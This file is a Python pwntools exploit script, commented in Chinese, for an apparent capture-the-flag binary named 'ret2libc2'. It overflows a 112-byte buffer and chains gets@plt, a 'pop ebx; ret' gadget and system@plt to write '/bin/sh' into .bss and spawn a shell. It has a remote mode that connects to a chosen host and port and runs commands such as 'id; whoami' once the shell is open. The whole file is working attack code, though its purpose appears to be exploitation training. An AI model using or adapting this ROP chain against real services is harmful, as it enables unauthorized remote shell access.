#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc2 方案一（堆栈平衡法）—— gets 写入 "/bin/sh"，用 pop ebx; ret 平衡栈槽。

赛题条件（32 位 / 动态链接 / NX / 无 Canary / 无 PIE）：
    程序有 system@plt 与 gets@plt，但 .rodata 中没有 "/bin/sh"。
    解决：先用 gets(buf2) 把 "/bin/sh" 写到 .bss，再调用 system(buf2)。

栈布局（低地址 -> 高地址）：
    [padding 112B]
    [gets@plt] [pop ebx; ret] [buf2]           <- gets(0, ?) 实际参数在 [esp+4]
    [system@plt] [0xdeadbeef] [buf2]           <- system(buf2)

    为什么需要 pop ebx; ret？
        cdecl 下 gets 的参数位于返回地址之后，gets 返回时这个参数槽仍然占着栈，
        直接接 system 会把 buf2 当成 system 的“返回地址”。pop ebx; ret 正好
        吃掉这个多余的 4 字节，使 system 的参数重新对齐。

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_ret2libc2_v1_pop.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2libc2"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112
BUF2 = 0x0804A080          # .bss 中一块可写空间


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)  # 等待目标真正进入 shell，避免把后续命令送进上一次 gets 的缓冲区
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    pop_ebx_ret = 0x0804843D       # ROPgadget --binary ret2libc2 --only "pop|ret"
    log.info(f"gets@plt={hex(gets_plt)} system@plt={hex(system_plt)} pop_ebx;ret={hex(pop_ebx_ret)} buf2={hex(BUF2)}")

    payload = flat(
        b"A" * OFFSET,
        gets_plt,          # 第一次劫持：gets(buf2)
        pop_ebx_ret,       # gets 的“返回地址” -> 弹掉下面那个参数槽
        BUF2,              # gets 的参数（同时被 pop ebx 吃掉）
        system_plt,        # 第二次劫持：system(buf2)
        0xDEADBEEF,        # system 的假返回地址
        BUF2,              # system 的参数 1
    )
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"What do you think ?")
    io.sendline(payload)
    io.sendline(b"/bin/sh")        # 被 gets(buf2) 读入
    get_shell(io)


if __name__ == "__main__":
    main()
